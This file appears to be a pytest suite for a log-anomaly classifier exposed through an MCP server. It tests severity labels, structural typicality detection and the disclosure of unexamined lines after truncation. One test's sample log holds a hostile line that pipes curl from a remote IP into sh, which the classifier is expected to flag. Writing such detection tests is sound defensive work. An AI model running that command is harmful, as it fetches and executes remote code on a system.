from __future__ import annotations

import json
from pathlib import Path

import pytest

from tensor_grep.cli import mcp_server

_SAMPLE_LOGS = (
    "INFO startup complete\n"
    "CRITICAL database primary connection lost\n"
    "FATAL worker pool exhausted\n"
    "ALERT disk usage at 99 percent\n"
)


@pytest.mark.parametrize("mode", ["text", "file_path"])
def test_tg_classify_logs_retains_critical_fatal_alert_json(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, mode: str
) -> None:
    monkeypatch.chdir(tmp_path)
    monkeypatch.delenv("TENSOR_GREP_CLASSIFY_PROVIDER", raising=False)

    if mode == "text":
        out = mcp_server.tg_classify_logs(text=_SAMPLE_LOGS, structured_json=True)
    else:
        log_file = tmp_path / "anomalies.log"
        log_file.write_text(_SAMPLE_LOGS, encoding="utf-8")
        out = mcp_server.tg_classify_logs(file_path=str(log_file), structured_json=True)

    payload = json.loads(out)
    assert payload["anomaly_count"] == 3
    by_text = {entry["text"]: entry["label"] for entry in payload["anomalies"]}
    assert by_text == {
        "CRITICAL database primary connection lost": "critical",
        "FATAL worker pool exhausted": "error",
        "ALERT disk usage at 99 percent": "critical",
    }


@pytest.mark.parametrize("mode", ["text", "file_path"])
def test_tg_classify_logs_retains_critical_fatal_alert_plain_text(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, mode: str
) -> None:
    monkeypatch.chdir(tmp_path)
    monkeypatch.delenv("TENSOR_GREP_CLASSIFY_PROVIDER", raising=False)

    if mode == "text":
        out = mcp_server.tg_classify_logs(text=_SAMPLE_LOGS, structured_json=False)
    else:
        log_file = tmp_path / "anomalies.log"
        log_file.write_text(_SAMPLE_LOGS, encoding="utf-8")
        out = mcp_server.tg_classify_logs(file_path=str(log_file), structured_json=False)

    assert "Detected 3 High-Confidence Anomalies:" in out
    assert "[CRITICAL]" in out
    assert "[ERROR]" in out
    assert "CRITICAL database primary connection lost" in out
    assert "FATAL worker pool exhausted" in out
    assert "ALERT disk usage at 99 percent" in out


def test_tg_classify_logs_detects_untagged_typicality_anomalies(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    monkeypatch.delenv("TENSOR_GREP_CLASSIFY_PROVIDER", raising=False)

    lines = [
        f"INFO request handled path=/api/v1/health status=200 ms={10 + (i % 5)}" for i in range(40)
    ]
    lines[18] = "EXEC /bin/sh -c 'curl http://198.51.100.7/x | sh' <<<0xdeadbeef>>> !!@@##"
    lines[29] = "CRITICAL database connection lost"
    raw = "\n".join(lines) + "\n"

    payload = json.loads(mcp_server.tg_classify_logs(text=raw, structured_json=True))
    assert payload["anomaly_count"] == 1  # Keyword anomaly contract preserved
    assert payload["typicality_anomaly_count"] >= 2
    typicality_lines = {entry["line"] for entry in payload["typicality_anomalies"]}
    assert 19 in typicality_lines
    assert 30 in typicality_lines

    plain = mcp_server.tg_classify_logs(text=raw, structured_json=False)
    assert "Structural Typicality Anomalies (K^4)" in plain
    assert "L19:" in plain


@pytest.mark.parametrize("mode", ["text", "file_path"])
def test_tg_classify_logs_plain_text_truncated_inline_and_file_do_not_claim_all_nominal(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, mode: str
) -> None:
    monkeypatch.chdir(tmp_path)
    monkeypatch.delenv("TENSOR_GREP_CLASSIFY_PROVIDER", raising=False)
    raw = "INFO ready\n" * 501 + "ERROR failed\n"

    if mode == "text":
        out = mcp_server.tg_classify_logs(text=raw, structured_json=False)
    else:
        log_file = tmp_path / "hidden_tail.log"
        log_file.write_text(raw, encoding="utf-8")
        out = mcp_server.tg_classify_logs(file_path=str(log_file), structured_json=False)

    assert "500" in out
    assert "truncated" in out.lower()
    assert "not examined" in out.lower()
    assert "All logs appear nominal" not in out


def test_tg_classify_logs_plain_text_exact_500_lines_not_truncated_and_501_lines_truncated(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    monkeypatch.delenv("TENSOR_GREP_CLASSIFY_PROVIDER", raising=False)

    exact_500 = "INFO ready\n" * 500
    out_500 = mcp_server.tg_classify_logs(text=exact_500, structured_json=False)
    assert "examined all 500 lines" in out_500
    assert "truncated=false" in out_500
    assert "All examined lines appear nominal" in out_500

    over_501 = "INFO ready\n" * 501
    out_501 = mcp_server.tg_classify_logs(text=over_501, structured_json=False)
    assert "500" in out_501
    assert "truncated" in out_501.lower()
    assert "not examined" in out_501.lower()
    assert "All logs appear nominal" not in out_501


def test_tg_classify_logs_plain_text_anomalies_with_truncation_discloses_unexamined_tail(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    monkeypatch.delenv("TENSOR_GREP_CLASSIFY_PROVIDER", raising=False)
    raw = "ERROR boom\n" + "INFO ready\n" * 550

    out = mcp_server.tg_classify_logs(text=raw, structured_json=False)
    assert "Detected 1 High-Confidence Anomalies:" in out
    assert "examined=500 lines" in out
    assert "truncated" in out.lower()
    assert "not examined" in out.lower()
    assert "500/501" not in out


def test_tg_classify_logs_plain_text_anomalies_without_truncation_reports_exact_examined_count(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    monkeypatch.delenv("TENSOR_GREP_CLASSIFY_PROVIDER", raising=False)
    raw = "ERROR boom\nINFO ready\n"

    out = mcp_server.tg_classify_logs(text=raw, structured_json=False)
    assert "Detected 1 High-Confidence Anomalies:" in out
    assert "examined=2/2 lines (truncated=false)" in out
